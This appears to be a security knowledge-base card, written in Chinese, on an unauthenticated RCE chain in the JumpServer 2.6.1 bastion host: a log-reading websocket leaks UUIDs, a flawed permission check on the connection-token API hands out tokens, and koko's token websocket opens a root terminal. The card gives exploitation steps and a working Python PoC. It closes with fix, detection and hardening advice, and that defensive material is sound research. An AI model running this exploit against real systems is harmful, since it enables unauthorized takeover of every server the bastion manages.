---
id: web-python-framework-jumpserver-celery-log-ws-connection-token-koko-unauth-rce
title: JumpServer 未授权 RCE 链：CeleryLogWebsocket 读日志泄露 user/asset/system_user，connection-token 的 user-only 参数整体放行换 20s token，koko /ws/token/ 无认证建立终端执行命令
type: scenario
domain: web
path: web/python/framework
technique: jumpserver-celery-log-ws-connection-token-koko-unauth-terminal-rce
tags:
- jumpserver
- bastion
- django
- websocket
- auth-bypass
- unauthenticated
- rce
- celery
- koko
- initial-access
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V948
  verified_at: '2026-11-18T03:58:24+08:00'
  notes: 已对照原文核对；22 张图全读：img06-10 修复提交（auth.py 删除 get_permissions 的 user-only AllowAny、ws.py connect 增加 is_authenticated/is_org_admin）与路由、img11-12 未授权 WS 读 /opt/jumpserver/logs/jumpserver 日志泄露 user/asset/system_user UUID、img13-14 connection-token ?user-only=1 换 20s token、img15-17 koko.js /koko/ws/token/ 与 webserver.go /token 路由未挂 middleSessionAuth、img18-22 TERMINAL_INIT/TERMINAL_DATA 执行 whoami 回显 root，均与卡片一致。PoC 按原文整理，路由/参数正确。原文只给环境 jumpserver-installer v2.6.1，未给受影响区间，未设 affected_versions。查重无同链卡（同产品其他卡机制不同）。未在本机复现
url: /docs/web/python/framework/web-python-framework-jumpserver-celery-log-ws-connection-token-koko-unauth-rce/
draft: false
kb_aliases:
- JumpServer 未授权 RCE
- CeleryLogWebsocket 日志泄露
- connection-token user-only 权限绕过
- koko ws token 未授权
- JumpServer 2.6.1 RCE
- 堡垒机未授权终端
---

## 一句话结论

JumpServer 2.6.1（原文环境）存在一条无需任何凭据的完整 RCE 链：`/ws/ops/tasks/log/` 的 `CeleryLogWebsocket` 连接不认证即可读任务日志，从 jumpserver 日志中拿到 `user/asset/system_user` 的 UUID；`/api/v1/users/connection-token/`（及 authentication 同名路由）的 `get_permissions` 只要 URL 带 `user-only` 参数就把整个视图设为 `AllowAny`，用泄露的 UUID 换取 20 秒有效的连接 token；koko 的 `/koko/ws/token/?target_id=<token>` 无会话认证，token 有效即以对应 system_user 身份建立到纳管资产的终端，发送 `TERMINAL_DATA` 即可执行命令（原文 whoami 得到 root）。

## 原理

- **信息泄露（CeleryLogWebsocket）**：`/ws/ops/tasks/log/` 的 `connect()` 直接 `self.accept()`，没有认证与权限判断；`receive()` 取 `data['task']` 作为 task_id 交给 `get_celery_task_log_path` 拼接日志路径（默认追加 `.log`）后持续读取并回传。把 task 指向 `/opt/jumpserver/logs/jumpserver` 即可读到 JumpServer 主日志，其中记录着认证/任务日志里的 `user`、`asset`、`system_user` 的 UUID 三元组。
- **权限判断缺陷（connection-token）**：`UserConnectionTokenApi.get_permissions` 实现为 `if self.request.query_params.get('user-only'): self.permission_classes = (AllowAny,)`——只判断 query 参数、不区分 HTTP 方法。因此携带 `?user-only=1` 的 POST 也会整体跳过 `IsOrgAdminOrAppUser`；POST 只需 `user/asset/system_user` 三个 UUID（`get_object_or_404` 校验存在），服务端生成 uuid token 存入 cache，20 秒后过期。
- **后端信任 token（koko）**：`/koko/ws/token/` 路由（`wsGroup.Group("/token")`）没有挂 `middleSessionAuth`，`processTokenWebsocket` 只用 `target_id` 向 Django 查询 `GetTokenAsset`，不校验调用者身份；token 有效即用其携带的 userID 调 `runTTY` 建立到 asset 的 TTY。前端 koko.js 里也能看到 `type=token` 时连 `/koko/ws/token/`。
- **三个缺陷的串联价值**：日志 WS 负责泄露三元组（正常使用过的堡垒机日志必然有）、connection-token 负责把三元组换成短期有效 token、koko 负责兑现 token 执行命令。任一环修复（原文修复提交同时改了 `ws.py` 增加登录+`is_org_admin` 校验、删除了 `get_permissions` 的 user-only 放行）链条即断。
- **危害**：`system_user` 通常是资产上的高权限账号（root/administrator），攻击者从外网未授权即可直接接管堡垒机纳管服务器，属于堡垒机整体失陷。

## 触发条件

- JumpServer 2.6.x（原文使用 jumpserver-installer v2.6.1）暴露 Web 前端与 koko 路径（默认 8080）。
- 目标曾产生过任务/认证日志，jumpserver 日志中含可用的 user/asset/system_user UUID（正常使用的堡垒机满足）。
- 攻击者能访问 `/ws/ops/tasks/log/`、`/api/v1/users/connection-token/`（或 `/api/v1/authentication/connection-token/`）与 `/koko/ws/token/`。
- 全程无需账号口令；仅限授权测试。

## 利用步骤

1. 连接 `ws://<target>/ws/ops/tasks/log/`，发送 `{"task":"/opt/jumpserver/logs/jumpserver"}`（服务端拼 `.log` 后缀），从返回日志中提取 `user`、`asset`、`system_user` 三个 UUID。
2. `POST http://<target>/api/v1/users/connection-token/?user-only=1`（或 `/api/v1/authentication/connection-token/?user-only=1`），JSON body 传入三个 UUID，拿到 `token`（20 秒有效）。
3. 20 秒内连接 `ws://<target>/koko/ws/token/?target_id=<token>`，先从服务端消息取 `id`。
4. 发送 `{"id":id,"type":"TERMINAL_INIT","data":"{\"cols\":164,\"rows\":17}"}` 初始化终端。
5. 发送 `{"id":id,"type":"TERMINAL_DATA","data":"whoami\r\n"}` 执行命令，从 `TERMINAL_DATA` 消息读回结果；原文得到 `root`。

## PoC

原文 PoC 核心（占位符替换目标地址与三个 UUID；需 `websockets`、`requests`）：

```python
import asyncio, json, requests, websockets

host = "http://<target>:8080"
data = {"user": "<user-uuid>", "asset": "<asset-uuid>", "system_user": "<system-user-uuid>"}

# 1) user-only 参数使 POST 也走 AllowAny，换取 20s token
res = requests.post(host + "/api/v1/users/connection-token/?user-only=1", json=data)
token = res.json()["token"]

async def run(cmd):
    target = "ws://" + host.replace("http://", "") + "/koko/ws/token/?target_id=" + token
    async with websockets.connect(target) as ws:
        resws = json.loads(await ws.recv())
        wid = resws["id"]
        init = json.dumps({"id": wid, "type": "TERMINAL_INIT", "data": "{\"cols\":164,\"rows\":17}"})
        await ws.send(init)
        for _ in range(20):
            await ws.recv()
        await ws.send(json.dumps({"id": wid, "type": "TERMINAL_DATA", "data": cmd + "\r\n"}))
        for _ in range(20):
            print(json.loads(await ws.recv())["data"])

asyncio.get_event_loop().run_until_complete(run("whoami"))
```

日志泄露步骤（WebSocket 客户端）：

```text
URL: ws://<target>/ws/ops/tasks/log/
Send: {"task": "/opt/jumpserver/logs/jumpserver"}
```

原文实测拿到 token 后在 koko 终端执行 `whoami` 回显 `root`。原文未提供自动化串联脚本，上述为按原文代码整理。

## 变体与关联

- **路径变体**：connection-token 同时注册在 `/api/v1/users/` 与 `/api/v1/authentication/` 下，两个路由都指向 `UserConnectionTokenApi`。
- **日志读取变体**：`task` 参数可指向其他 `.log` 文件（任务日志、认证日志），从中收集更多 user/asset/system_user 组合，提高命中高权限资产的概率。
- **关联**：同产品默认口令接管资产见 [[pentest-initial-access-jumpserver-default-admin-password-asset-takeover]]；配置文件泄露 AccessKey 枚举资产见 [[pentest-lateral-movement-jumpserver-accesskey-api-asset-enumeration]]；认证后 Playbook RCE 见 [[web-python-framework-jumpserver-playbook-unicode-keyword-bypass-local-rce]]。
- **通用模式**："日志读取 WS 泄露标识符 + token API 权限判断只看参数名 + 后端组件只信任 token" 是堡垒机/运维平台常见的三段式未授权链，审计时可分别搜索 websocket consumer 的 connect 认证、DRF `get_permissions` 的条件分支、Go 侧 ws 路由是否挂 middleware。

## 检测与防御

- **升级**：升级到修复版本（原文修复提交为 `ws.py` 的 `connect()` 增加 `user.is_authenticated and user.is_org_admin` 检查、删除 `get_permissions` 的 `user-only` AllowAny 分支）；排查所有使用 `user-only` 参数的客户端逻辑。
- **检测**：未认证来源连接 `/ws/ops/tasks/log/` 且 `task` 值指向 `/opt/jumpserver/logs/`；`connection-token` 接口带 `user-only` 参数的 POST；短时间内 token 生成后立即出现 `/koko/ws/token/` 连接与 `TERMINAL_INIT/TERMINAL_DATA` 消息；终端会话来源 IP 与 token 对应用户历史 IP 不一致。
- **加固**：JumpServer 与 koko 端口只对运维网段开放，不暴露公网；前置统一认证网关；日志中避免输出过多内部对象 UUID（降低泄露价值）；开启审计告警并对堡垒机做定期漏洞扫描。
